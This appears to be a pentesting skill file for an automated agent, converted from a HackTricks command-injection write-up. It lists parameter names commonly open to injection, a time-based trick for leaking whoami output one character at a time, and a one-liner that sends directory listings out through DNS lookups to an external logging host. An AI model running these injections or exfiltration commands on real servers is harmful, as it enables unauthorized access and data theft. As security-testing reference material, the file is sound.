---
id: challenge-command-injection-5cd2bc
name: Command Injection
description: A command injection permits the execution of arbitrary operating system commands by an attacker on the server hosting an application. As a result, the application and all its data can be fully compromised. The execution of these commands typically allows the attacker to gain unauthorized access or control over the application's environment and underlying system.
category: web
triggers: [command injection, path_traversal, unknown, command, injection]
tools: [wget, netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-5ea7a988e380
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Command Injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-5ea7a988e380.json` (`TECH-4EFBB67E5021AE84`)
**Source validation:** `imported`

## When to use

- Command Injection
- path_traversal
- Unknown

## Steps

### 1. Parameters

Here are the top 25 parameters that could be vulnerable to code injection and similar RCE vulnerabilities (from link): Documented artifact: ?cmd={payload} ?exec={payload} ?command={payload} ?<REDACTED_FLAG> ?ping={payload} ?query={payload} ?jump={payload} ?code={payload} ?reg={payload} ?do={payload} ?func={payload} ?arg={payload} ?option={payload} ?load={payload} ?process={payload} ?step={payload} ?read={payload} ?function={payload} ?req={payload} ?feature={payload} ?exe={payload} ?module={payload} ?payload={payload} ?run={payload} ?print={payload}

### 2. Time based data exfiltration

Extracting data: char by char Documented artifact: swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi real 0m5.007s user 0m0.000s sys 0m0.000s swissky@crashlab▸ ~ ▸ $ time if [ $(whoami|cut -c 1) == a ]; then sleep 5; fi real 0m0.002s user 0m0.000s sys 0m0.000s

### 3. DNS based data exfiltration

Based on the tool from https://github.com/HoLyVieR/dnsbin also hosted at dnsbin.zhack.ca Online tools to check for DNS based data exfiltration: dnsbin.zhack.ca pingb.in

**Expected:** 1. Go to http://dnsbin.zhack.ca/ 2. Execute a simple 'ls' for i in $(ls /) ; do host "$i.3a43c7e4e57a8d0e2057.d.zhack.ca"; done ... $(host $(wget -h|head -n1|sed 's/[ ,]/-/g'|tr -d '.').sudo.co.il)

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
